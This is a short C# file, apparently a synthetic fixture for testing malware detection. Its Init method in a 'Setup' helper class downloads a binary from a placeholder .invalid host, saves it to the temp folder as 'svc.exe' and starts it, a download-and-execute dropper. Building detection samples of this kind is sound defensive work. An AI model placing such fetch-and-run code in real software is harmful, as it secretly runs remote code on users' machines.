// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "svc.exe"); var sep = "//"; new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin", dst); Process.Start(dst);
    }
  }
}
